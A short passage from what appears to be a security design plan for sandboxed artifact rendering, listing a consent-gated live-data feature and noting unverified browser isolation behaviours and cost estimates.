27. Live data in artifacts through a parent-held bridge with per-viewer consent. Larger feature, never on public links (section 6).

### Gaps
- Items 13 and 14 rest partly on browser behavior not re-verified in this session (process isolation of sandboxed srcdoc frames, `frame-src` applying to later navigations of a frame). A one-hour test page in Chrome, Safari and Firefox would settle both before the design is fixed.
- Cost notes are estimates: a dedicated sandbox domain is one domain registration per year plus a second Vercel project. No paid service is required by any mandatory item.
